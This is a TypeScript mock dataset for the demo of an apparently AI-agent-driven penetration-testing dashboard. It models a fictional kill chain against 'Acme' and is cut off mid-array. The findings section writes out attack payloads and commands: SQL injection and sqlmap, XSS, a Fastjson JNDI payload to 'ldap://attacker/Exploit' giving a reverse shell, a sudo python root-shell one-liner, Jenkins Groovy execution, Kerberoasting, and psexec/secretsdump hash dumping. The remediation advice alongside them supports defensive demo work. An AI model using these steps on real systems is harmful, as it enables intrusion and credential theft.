// Rich mock dataset for the Vercel demo (NEXT_PUBLIC_MOCK=1). Shapes track the
// current backend contract in lib/api.ts + lib/types.ts. All data is static and
// self-consistent (one company "Acme", a few tasks, findings, exploration graph,
// sessions/activity, traffic, agents, etc.) so every page looks populated.

import type {
  Activity,
  Agent,
  AgentDetail,
  AgentModels,
  Asset,
  Audit,
  Blocker,
  BrowserLink,
  Company,
  Conversation,
  ConvTokenSummary,
  DailyTokenBucket,
  Edge,
  Finding,
  FindingAsset,
  HuntProgram,
  HuntProgramDetail,
  HuntProgramRef,
  HuntSchedule,
  HuntTestAccount,
  InterceptApprovalRow,
  InterceptAudit,
  InterceptPending,
  InterceptRule,
  ListedModel,
  LLMPoolStatus,
  LLMProfile,
  LLMTask,
  MCPServer,
  MCPTool,
  MissingSkill,
  OwnProgram,
  PromptVar,
  PromptVersion,
  SessionTokenUsage,
  Settings,
  SkillCall,
  SkillItem,
  Stats,
  Task,
  TaskCategory,
  TaskNode,
  TaskTemplate,
  TokenTotal,
  TokenUsage,
  Tool,
  TrafficDetail,
  TrafficHost,
  TrafficResp,
  TrafficStreamMessage,
  WorkingAgent,
} from "@/lib/types";

import type { TaskJepaView } from "../api";

const T = (iso: string) => iso; // readability helper for timestamps

// ── Tasks ──────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

// The demo tracks explicit Off separately from the API's public task shape.
export const tasks: (Task & { target_gate_opt_out?: boolean })[] = [
  {
    id: "t-acme-web",
    name: "Acme external web & admin",
    category_id: 1,
    category_name: "External assessment",
    description: "External penetration of the Acme official site and admin (acme.com)",
    goal: "Gain admin access to acme.com and confirm user sensitive data can be read.",
    status: "running",
    target_gate: true,
    target_gate_opt_out: false,
    turbo: false,
    auto_open_hosts: false,
    no_accounts: false,
    bug_hunt: false,
    created_at: T("2026-11-12T09:12:00Z"),
    created_unix: 1795079520,
    last_activity: T("2026-11-14T03:58:22Z"),
    last_activity_unix: 1795233502,
    paused: false,
    active: true,
    in_flight: 3,
    findings: { critical: 1, high: 2, medium: 1, low: 0 },
    stalled: false,
    goals_total: 5,
    goals_met: 2,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    cost: { usd: 5.16, plan_calls: 0, unpriced_calls: 0 },
    tokens: { input_tokens: 1284500, output_tokens: 96320, cache_read_tokens: 890400, cache_write_tokens: 132000 },
  },
  {
    id: "t-acme-api",
    name: "Acme API authz & injection",
    category_id: 2,
    category_name: "API focus",
    description: "Authorization bypass and injection testing on api.acme.com",
    goal: "Assess authorization bypass (IDOR) and injection risks on the api.acme.com order/user APIs.",
    status: "running",
    target_gate: true,
    target_gate_opt_out: false,
    turbo: false,
    auto_open_hosts: false,
    no_accounts: false,
    bug_hunt: false,
    created_at: T("2026-11-13T14:05:00Z"),
    created_unix: 1795182900,
    last_activity: T("2026-11-14T03:40:10Z"),
    last_activity_unix: 1795232410,
    paused: false,
    active: false,
    in_flight: 2,
    findings: { critical: 0, high: 1, medium: 1, low: 0 },
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web"],
    cost: { usd: 0.004, plan_calls: 0, unpriced_calls: 0 },
    tokens: { input_tokens: 642300, output_tokens: 51200, cache_read_tokens: 401000, cache_write_tokens: 60000 },
  },
  {
    id: "t-shop-pay",
    name: "Shop payment flows",
    category_id: 2,
    category_name: "API focus",
    description: "shop.acme.com payment and order flows",
    goal: "Assess authorization bypass, amount tampering and race condition risks on the payment and order APIs.",
    status: "paused",
    target_gate: false,
    target_gate_opt_out: true,
    turbo: false,
    auto_open_hosts: false,
    no_accounts: false,
    bug_hunt: false,
    created_at: T("2026-11-10T08:30:00Z"),
    created_unix: 1794904200,
    last_activity: T("2026-11-11T18:40:10Z"),
    last_activity_unix: 1795027210,
    paused: true,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "paused",
    llm_profile_id: 2,
    llm_profile_ids: [2, 1],
    active_llm_profile_id: 2,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web", "t-acme-api"],
    cost: { usd: 0, plan_calls: 122, unpriced_calls: 0 },
    tokens: { input_tokens: 233000, output_tokens: 18700, cache_read_tokens: 120000, cache_write_tokens: 22000 },
  },
  {
    id: "t-vpn-edge",
    name: "Perimeter recon",
    category_id: 1,
    category_name: "External assessment",
    description: "External attack surface reconnaissance (VPN / perimeter services)",
    goal: "Identify exploitable perimeter services exposed by acme.com.",
    status: "done",
    target_gate: true,
    target_gate_opt_out: false,
    turbo: false,
    auto_open_hosts: false,
    no_accounts: false,
    bug_hunt: false,
    created_at: T("2026-11-06T08:00:00Z"),
    created_unix: 1794556800,
    completed_at: T("2026-11-08T22:11:00Z"),
    completed_unix: 1794780660,
    last_activity: T("2026-11-08T22:11:00Z"),
    last_activity_unix: 1794780660,
    paused: false,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 3,
    goals_met: 3,
    engine_mode: "idle",
    llm_profile_id: 1,
    llm_profile_ids: [1],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 512000, output_tokens: 40100, cache_read_tokens: 300000, cache_write_tokens: 41000 },
  },
];

export const taskCategories: TaskCategory[] = [
  {
    id: 1,
    name: "External assessment",
    task_count: 2,
    created_at: T("2026-11-06T08:00:00Z"),
    updated_at: T("2026-11-13T08:00:00Z"),
  },
  {
    id: 2,
    name: "API focus",
    task_count: 2,
    created_at: T("2026-11-07T08:00:00Z"),
    updated_at: T("2026-11-12T08:00:00Z"),
  },
];

export const taskTemplates: TaskTemplate[] = [
  {
    id: 1,
    name: "External web penetration",
    description:
      "Black-box penetration testing of the target's internet-facing exposure, covering sites, APIs and common admin entry points.",
    goal: "Identify and verify security issues that could lead to unauthorized access, sensitive data exposure or server compromise.",
    created_at: T("2026-11-08T08:00:00Z"),
    updated_at: T("2026-11-13T08:00:00Z"),
  },
  {
    id: 2,
    name: "API authorization bypass focus",
    description: "Focused testing of the target API's authentication, object-level authorization and role boundaries.",
    goal: "Confirm whether IDOR, horizontal and vertical privilege escalation, and bulk data access risks exist.",
    created_at: T("2026-11-07T08:00:00Z"),
    updated_at: T("2026-11-12T08:00:00Z"),
  },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => ({
    input_tokens: a.input_tokens + (t.tokens?.input_tokens ?? 0),
    output_tokens: a.output_tokens + (t.tokens?.output_tokens ?? 0),
    cache_read_tokens: a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0),
    cache_write_tokens: a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0),
  }),
  { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
);

// ── Stats ──────────────────────────────────────────────────────────────────
export function stats(
  taskId?: string,
  state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {},
): Stats & { active_task?: unknown } {
  const taskList = state.tasks ?? tasks;
  const findingList = state.findings ?? findings;
  const base: Stats = {
    assets: assets.length,
    engine_mode: "exploring",
    llm_configured: true,
    roe_enabled: true,
    findings_confirmed: findingList.filter((f) => f.severity !== "low").length,
  };
  const selectedTaskID = taskId ?? state.activeTask ?? ACTIVE_TASK;
  const t = taskList.find((item) => item.id === selectedTaskID);
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    findings_confirmed: findingList.filter((f) => f.task_id === t.id).length,
    active_task: {
      id: t.id,
      in_flight: t.in_flight,
      goals_total: t.goals_total,
      goals_met: t.goals_met,
      engine_mode: t.engine_mode,
      paused: t.paused,
    },
  };
}

// ── Company + Assets (new unified model) ─────────────────────────────────────
export const companies: Company[] = [
  {
    id: 1,
    name: "Acme Corp",
    logo: "",
    asset_count: 18,
    scope: [
      { id: 1, company_id: 1, kind: "domain", domain: "acme.com", raw: "acme.com", reason: "primary domain" },
      { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
      { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
    ],
  },
];

export const assets: Asset[] = [
  {
    id: 1,
    type: "root_domain",
    company_id: 1,
    task_ids: [1],
    domain: "acme.com",
    root_domain: "acme.com",
    icp: "Beijing ICP filing 2021xxxx",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-11-14T02:00:00Z"),
  },
  {
    id: 2,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "www.acme.com",
    root_domain: "acme.com",
    record_type: "CNAME",
    record_value: "acme.com",
    last_seen: T("2026-11-14T02:01:00Z"),
  },
  {
    id: 3,
    type: "subdomain",
    company_id: 1,
    task_ids: [2],
    domain: "api.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.11"],
    last_seen: T("2026-11-14T02:02:00Z"),
  },
  {
    id: 4,
    type: "subdomain",
    company_id: 1,
    task_ids: [3],
    domain: "shop.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.12"],
    last_seen: T("2026-11-14T02:03:00Z"),
  },
  {
    id: 5,
    type: "subdomain",
    company_id: 1,
    task_ids: [4],
    domain: "vpn.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["198.51.100.20"],
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 6,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "admin.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-11-14T02:04:00Z"),
  },
  {
    id: 7,
    type: "ip",
    company_id: 1,
    task_ids: [1, 2],
    ip: "203.0.113.10",
    c_segment: "203.0.113.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 443, service: "https" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-11-14T02:05:00Z"),
  },
  {
    id: 8,
    type: "ip",
    company_id: 1,
    task_ids: [2],
    ip: "203.0.113.11",
    c_segment: "203.0.113.0",
    open_ports: [{ port: 443, service: "https" }],
    last_seen: T("2026-11-14T02:06:00Z"),
  },
  {
    id: 9,
    type: "ip",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    c_segment: "198.51.100.0",
    open_ports: [
      { port: 443, service: "https" },
      { port: 500, service: " isakmp" },
    ],
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 10,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "203.0.113.10",
    port: 443,
    service_type: "https",
    service_name: "nginx/1.24.0",
    last_seen: T("2026-11-14T02:07:00Z"),
  },
  {
    id: 11,
    type: "service",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    port: 22,
    service_type: "ssh",
    service_name: "OpenSSH 8.9p1",
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 12,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com",
    app_name: "Acme official site",
    category: "corp",
    status_code: 200,
    content_length: 48213,
    page_title: "Acme Corp — Official Website",
    technologies: ["Nginx", "React", "Cloudflare"],
    favicon_mmh3: "-1580860059",
    last_seen: T("2026-11-14T02:08:00Z"),
  },
  {
    id: 13,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com",
    app_name: "Admin console",
    category: "admin",
    status_code: 200,
    content_length: 12044,
    page_title: "Acme Admin Login",
    technologies: ["Nginx", "Vue", "Element-UI"],
    last_seen: T("2026-11-14T02:09:00Z"),
  },
  {
    id: 14,
    type: "app",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com",
    app_name: "REST API",
    category: "api",
    status_code: 401,
    content_length: 45,
    page_title: "",
    technologies: ["Kong", "Node.js"],
    last_seen: T("2026-11-14T02:10:00Z"),
  },
  {
    id: 15,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/orders",
    method: "GET",
    status_code: 200,
    params: [
      { name: "id", in: "query" },
      { name: "page", in: "query" },
    ],
    last_seen: T("2026-11-14T02:11:00Z"),
  },
  {
    id: 16,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/users/me",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-11-14T02:12:00Z"),
  },
  {
    id: 17,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com/login",
    method: "POST",
    status_code: 200,
    params: [{ name: "username" }, { name: "password" }],
    last_seen: T("2026-11-14T02:13:00Z"),
  },
  {
    id: 18,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com/search",
    method: "GET",
    status_code: 200,
    params: [{ name: "q", in: "query" }],
    last_seen: T("2026-11-14T02:14:00Z"),
  },
  // Internal assets (DMZ → internal lateral discovery)
  {
    id: 19,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.0.20.15",
    c_segment: "10.0.20.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-11-13T15:40:00Z"),
  },
  {
    id: 20,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    c_segment: "10.10.10.0",
    open_ports: [
      { port: 88, service: "kerberos" },
      { port: 389, service: "ldap" },
      { port: 445, service: "smb" },
    ],
    last_seen: T("2026-11-13T21:00:00Z"),
  },
  {
    id: 21,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.5",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 445, service: "smb" }],
    last_seen: T("2026-11-13T21:00:00Z"),
  },
  {
    id: 22,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 8080, service: "http-proxy" }],
    last_seen: T("2026-11-13T21:00:00Z"),
  },
  {
    id: 23,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    port: 8080,
    service_type: "http",
    service_name: "Jenkins 2.289",
    last_seen: T("2026-11-13T21:35:00Z"),
  },
  {
    id: 24,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    port: 445,
    service_type: "smb",
    service_name: "Windows Server 2019 DC",
    last_seen: T("2026-11-13T23:55:00Z"),
  },
  {
    id: 25,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080",
    app_name: "Jenkins (internal)",
    category: "ci",
    status_code: 200,
    content_length: 14200,
    page_title: "Jenkins Dashboard",
    technologies: ["Jenkins", "Java"],
    last_seen: T("2026-11-13T21:35:00Z"),
  },
  {
    id: 26,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080/script",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-11-13T21:35:00Z"),
  },
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => {
  m[a.type] = (m[a.type] ?? 0) + 1;
  return m;
}, {});

// assetRef turns an asset id into the asset reference attached to a finding (label follows the same
// priority order as the backend coverageNodeLabel: URL > domain > IP > app name). The "By asset" view's tree relies on these references
// to attach findings to assets.
function assetRef(id: number): FindingAsset {
  const asset = assets.find((candidate) => candidate.id === id);
  if (!asset) throw new Error(`mock assetRef: unknown asset ${id}`);
  return {
    id: String(id),
    type: asset.type,
    label: asset.url || asset.domain || asset.ip || asset.app_name || String(id),
  };
}

// ── Findings ─────────────────────────────────────────────────────────────────
export const findings: Finding[] = [
  {
    id: "f-1",
    assets: [assetRef(18)],
    vulnclass: "SQL Injection",
    name: "Error-based SQL injection in the site search API",
    severity: "high",
    status: "pending",
    report:
      '## Vulnerability Overview\n\n`www.acme.com/search` has **error-based SQL injection** (MSSQL) in the `q` parameter, allowing reads of the database version, schema and even sensitive data.\n\n## Impact\n\n- The table structure and user/order data of the `acme_prod` database can be read\n- Error echo makes it quick to build exploits; high risk\n\n## Reproduction Steps\n\n1. Trigger the error-based injection:\n\n```\nGET /search?q=1\' AND 1=CONVERT(int,@@version)--\n```\n\n2. The response echoes the MSSQL version error, confirming injectability\n3. Enumerate databases further: `sqlmap -u "https://www.acme.com/search?q=1" --dbs`\n\n## Remediation\n\n- Switch everything to parameterized queries / prepared statements and eliminate string concatenation\n- Disable verbose error echo in production\n- Least privilege for the database account; disable dangerous extensions such as `xp_cmdshell`\n',
    summary: "Error-based SQL injection in the q parameter of www.acme.com/search",
    evidence:
      "GET /search?q=1' AND 1=CONVERT(int,@@version)-- → returns an MSSQL version error; the schema can be read.",
    intent_id: "i-2",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-14T01:20:00Z"),
  },
  {
    id: "f-2",
    assets: [assetRef(15)],
    vulnclass: "IDOR",
    severity: "high",
    status: "pending",
    summary: "api.acme.com/v1/orders?id= can read other users' orders without authorization",
    evidence:
      "Changing id=1001 to id=1002 returns another user's order (including shipping address and phone number); no ownership check.",
    intent_id: "i-5",
    task_id: "t-acme-api",
    task_description: "Authorization bypass and injection testing on api.acme.com",
    ts: T("2026-11-14T02:44:00Z"),
  },
  {
    id: "f-3",
    assets: [assetRef(3)],
    vulnclass: "Weak JWT",
    severity: "high",
    status: "pending",
    summary: "API JWT uses a weak key and can be cracked offline to forge tokens",
    evidence:
      "HS256 with the key 'secret'; john cracks it in 5 seconds → any sub can be forged to bypass authorization.",
    task_id: "t-acme-api",
    task_description: "Authorization bypass and injection testing on api.acme.com",
    ts: T("2026-11-14T03:02:00Z"),
  },
  {
    id: "f-4",
    assets: [assetRef(18)],
    vulnclass: "Reflected XSS",
    severity: "medium",
    status: "pending",
    summary: "Search page does not escape the q parameter; reflected XSS",
    evidence: "q=<script>alert(document.domain)</script> is echoed verbatim in the result title.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T22:10:00Z"),
  },
  {
    id: "f-5",
    assets: [assetRef(2)],
    vulnclass: "Exposed .git",
    severity: "medium",
    status: "pending",
    summary: "www.acme.com exposes the .git directory; source code can be recovered",
    evidence:
      "GET /.git/HEAD → 200; git-dumper recovered the backend source with a commented database connection string.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T20:30:00Z"),
  },
  {
    id: "f-6",
    assets: [assetRef(17)],
    vulnclass: "Default Credentials",
    severity: "high",
    status: "pending",
    summary: "admin.acme.com admin console uses the default credentials admin/admin123",
    evidence: "Login succeeded, entered the admin console, and can manage users and orders.",
    intent_id: "i-3",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-14T03:50:00Z"),
  },
  {
    id: "f-7",
    assets: [assetRef(17)],
    vulnclass: "Open Redirect",
    severity: "low",
    status: "pending",
    summary: "The next parameter after login allows arbitrary redirects",
    evidence: "/login?next=https://evil.example redirects 302 to an external site after login.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T19:12:00Z"),
  },
  {
    id: "f-8",
    assets: [assetRef(17)],
    vulnclass: "Missing Rate Limit",
    severity: "medium",
    status: "pending",
    summary: "Login endpoint has no rate limit and can be brute-forced",
    evidence: "1000 attempts/minute with no lockout and no captcha.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T18:40:00Z"),
  },
  {
    id: "f-9",
    assets: [assetRef(16)],
    vulnclass: "Verbose Error",
    severity: "low",
    status: "pending",
    summary: "API 500 returns a stack trace, leaking paths and framework versions",
    evidence: "A triggered 500 returned a Node.js stack trace, leaking absolute paths and dependency versions.",
    task_id: "t-acme-api",
    task_description: "Authorization bypass and injection testing on api.acme.com",
    ts: T("2026-11-13T23:05:00Z"),
  },
  {
    id: "f-10",
    assets: [assetRef(4)],
    vulnclass: "Outdated Component",
    severity: "medium",
    status: "pending",
    summary: "shop uses an outdated component with a known RCE",
    evidence: "Fingerprinting identified component v2.3.1, matching the CVE-2024-xxxx deserialization RCE.",
    task_id: "t-shop-pay",
    task_description: "shop.acme.com payment and order flows",
    ts: T("2026-11-11T15:00:00Z"),
  },
  // ── High findings along the external→internal kill chain (active task) ──
  {
    id: "f-11",
    vulnclass: "Hardcoded Credentials",
    severity: "high",
    status: "pending",
    summary: "Hardcoded database credentials sa/Acme@2021 in the leaked source",
    evidence:
      "git-dumper recovered www.acme.com/.git and obtained config.php containing a plaintext DB password, later confirmed to be reusable internally.",
    intent_id: "ig",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T20:36:00Z"),
  },
  {
    id: "f-12",
    assets: [assetRef(4)],
    vulnclass: "Deserialization RCE",
    name: "Fastjson deserialization remote command execution on the shop mall",
    severity: "critical",
    status: "confirmed",
    report:
      '## Vulnerability Overview\n\nThe `/api/import` endpoint of `shop.acme.com` uses **Fastjson 1.2.24** to parse user-controlled JSON without `safeMode` enabled; an attacker can designate an arbitrary class via `@type` to trigger **JNDI injection → remote command execution**.\n\n## Impact\n\n- An unauthenticated attacker can execute arbitrary commands on the DMZ web server (`www-data@dmz-web01`)\n- Combined with later privilege escalation, it becomes a foothold into the internal network\n\n## Reproduction Steps\n\n1. Build the JNDI payload:\n\n```json\n{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}\n```\n\n2. `POST /api/import`, `Content-Type: application/json`\n3. The target calls back to dnslog and a reverse shell lands\n\n## Remediation\n\n- Upgrade Fastjson to **1.2.83+** and enable `safeMode`\n- Add authentication and origin validation to `/api/import`\n- Egress restriction: forbid business servers from initiating LDAP/RMI connections\n',
    summary: "Fastjson 1.2.24 deserialization remote command execution on shop.acme.com",
    evidence:
      "POST /api/import with a JNDI payload (@type:JdbcRowSetImpl) → calls back to dnslog and lands a reverse shell (www-data@dmz-web01).",
    intent_id: "i7",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T15:40:00Z"),
  },
  {
    id: "f-13",
    assets: [assetRef(19)],
    vulnclass: "Privilege Escalation",
    severity: "high",
    status: "pending",
    summary: "DMZ foothold sudo NOPASSWD misconfiguration allows local privilege escalation to root",
    evidence:
      "sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' gets root directly.",
    intent_id: "i8",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T16:20:00Z"),
  },
  {
    id: "f-14",
    assets: [assetRef(19), assetRef(21)],
    vulnclass: "Network Segmentation",
    severity: "medium",
    status: "pending",
    summary: "DMZ host has dual NICs directly connected to the internal network; perimeter isolation is broken",
    evidence:
      "dmz-web01's second NIC is on 10.10.10.0/24 and can reach the domain controller/file server/Jenkins directly from the DMZ, bypassing network segmentation.",
    intent_id: "i9",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T21:00:00Z"),
  },
  {
    id: "f-15",
    assets: [assetRef(26)],
    vulnclass: "Unauthenticated RCE",
    severity: "high",
    status: "pending",
    summary: "Unauthenticated Script Console remote command execution on the internal Jenkins",
    evidence:
      "GET /script executes Groovy without login: 'whoami'.execute().text → SYSTEM; also exported the domain account acme\\svc_deploy from the credentials store.",
    intent_id: "i11",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T21:50:00Z"),
  },
  {
    id: "f-16",
    assets: [assetRef(21)],
    vulnclass: "Kerberoasting",
    severity: "high",
    status: "pending",
    summary: "Domain service account svc_sql is Kerberoastable with a weak password",
    evidence:
      "GetUserSPNs requested svc_sql's TGS; hashcat -m 13100 cracked Sql@2020 offline; the account is in the SQL admin group.",
    intent_id: "i12",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T23:20:00Z"),
  },
  {
    id: "f-17",
    assets: [assetRef(20)],
    vulnclass: "Domain Compromise",
    name: "Full control of the internal domain controller DC01 (Domain Admin)",
    severity: "critical",
    status: "confirmed",
    report:
      "## Vulnerability Overview\n\nA DMZ foothold was gained via the external Fastjson RCE, then sudo privilege escalation, dual-NIC traversal and the unauthenticated Jenkins RCE yielded the domain account `svc_deploy`; the account belongs to **Domain Admins**, giving full control of the domain controller **DC01**.\n\n## Impact\n\n- Domain administrator access obtained; all hosts and accounts in the domain can be controlled\n- `secretsdump` exported the whole domain's NTLM hashes (including `krbtgt`), enabling golden tickets for long-term persistence\n- Internal target met\n\n## Reproduction Steps\n\n1. Log in as `svc_deploy` and export hashes:\n\n```\npsexec.py acme/svc_deploy@10.10.10.10\nsecretsdump.py acme/svc_deploy@10.10.10.10\n```\n\n2. Obtain SYSTEM on DC01 and export every hash in the domain\n\n## Remediation\n\n- Trim service account privileges, move them out of Domain Admins, and enforce tiering\n- Reset `krbtgt` twice in a row and rotate service account passwords to strong ones\n- Fix the DMZ→internal perimeter isolation and the RCE/privilege escalation chain above\n",
    summary: "Domain controller DC01 taken (Domain Admin) — internal target met",
    evidence:
      "svc_deploy belongs to Domain Admins; psexec.py logged into DC01 with it to get SYSTEM, and secretsdump exported the whole domain's NTLM hashes (including krbtgt), completing control of the target.",
    intent_id: "i13",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-14T00:20:00Z"),
  },
];

// ── Exploration graph (active task) ──────────────────────────────────────────
// Current model: the root is a fact/state=origin (rendered as "Origin"); payload is a JSON string,
// goals read text and everything else reads summary. Structure: root→goal(spawns)→intent(spawns)→fact/finding(yields),
// finding→goal(proves), hint→intent(derived_from).
const P = (o: Record<string, string>) => JSON.stringify(o);

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: [
    {
      id: "root",
      type: "fact",
      payload: P({ summary: "Root: acme.com external→internal in-depth penetration" }),
      priority: 0,
      state: "origin",
      origin: "system",
      ts: T("2026-11-12T09:12:00Z"),
    },

    // ── Goals (decomposed by the goals agent, escalating toward the internal target as findings arrive) ──
    {
      id: "g1",
      type: "goal",
      payload: P({ text: "Gain admin access to acme.com" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-11-12T09:13:00Z"),
    },
    {
      id: "g2",
      type: "goal",
      payload: P({ text: "Read user sensitive data" }),
      priority: 8,
      state: "open",
      origin: "goals",
      ts: T("2026-11-12T09:13:00Z"),
    },
    {
      id: "g3",
      type: "goal",
      payload: P({ text: "Break through the DMZ from the outside and establish an internal foothold" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-11-13T14:10:00Z"),
    },
    {
      id: "g4",
      type: "goal",
      payload: P({ text: "Move laterally internally and take the internal target domain controller DC01" }),
      priority: 10,
      state: "met",
      origin: "goals",
      ts: T("2026-11-13T20:00:00Z"),
    },

    // ── Layer 1 · External reconnaissance / external findings ──
    {
      id: "i1",
      type: "intent",
      payload: P({ summary: "acme.com subdomain enumeration and port scanning" }),
      priority: 6,
      state: "done",
      origin: "planner",
      ts: T("2026-11-12T09:20:00Z"),
    },
    {
      id: "i2",
      type: "intent",
      payload: P({ summary: "Admin console default / weak credential testing" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-11-14T03:30:00Z"),
    },
    {
      id: "i3",
      type: "intent",
      payload: P({ summary: "Enumerate admin console features and user data APIs" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-11-14T03:55:00Z"),
    },
    {
      id: "i4",
      type: "intent",
      payload: P({ summary: "SQL injection probing on the www.acme.com/search page" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T22:00:00Z"),
    },
    {
      id: "i5",
      type: "intent",
      payload: P({ summary: "Authorization bypass (IDOR) testing on the api.acme.com order API" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-11-14T02:30:00Z"),
    },
    {
      id: "ig",
      type: "intent",
      payload: P({ summary: "www.acme.com .git source leak and hardcoded credential extraction" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T20:20:00Z"),
    },

    // ── Layer 2 · Breaking through the DMZ to establish a foothold ──
    {
      id: "i6",
      type: "intent",
      payload: P({ summary: "shop.acme.com component fingerprinting and CVE correlation" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T14:20:00Z"),
    },
    {
      id: "i7",
      type: "intent",
      payload: P({ summary: "Trigger the shop deserialization RCE and obtain a reverse shell" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T15:10:00Z"),
    },
    {
      id: "i8",
      type: "intent",
      payload: P({ summary: "Local information gathering on the DMZ foothold and escalation to root" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T16:00:00Z"),
    },

    // ── Layer 3 · Internal lateral depth (multi-layer testing) ──
    {
      id: "i9",
      type: "intent",
      payload: P({ summary: "Internal host discovery using the foothold as a pivot" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T20:30:00Z"),
    },
    {
      id: "i10",
      type: "intent",
      payload: P({ summary: "Internal credential reuse and password spraying" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-11-14T03:40:00Z"),
    },
    {
      id: "i11",
      type: "intent",
      payload: P({ summary: "Unauthenticated Groovy script execution (RCE) on the internal Jenkins" }),
      priority: 9,
      state: "done",
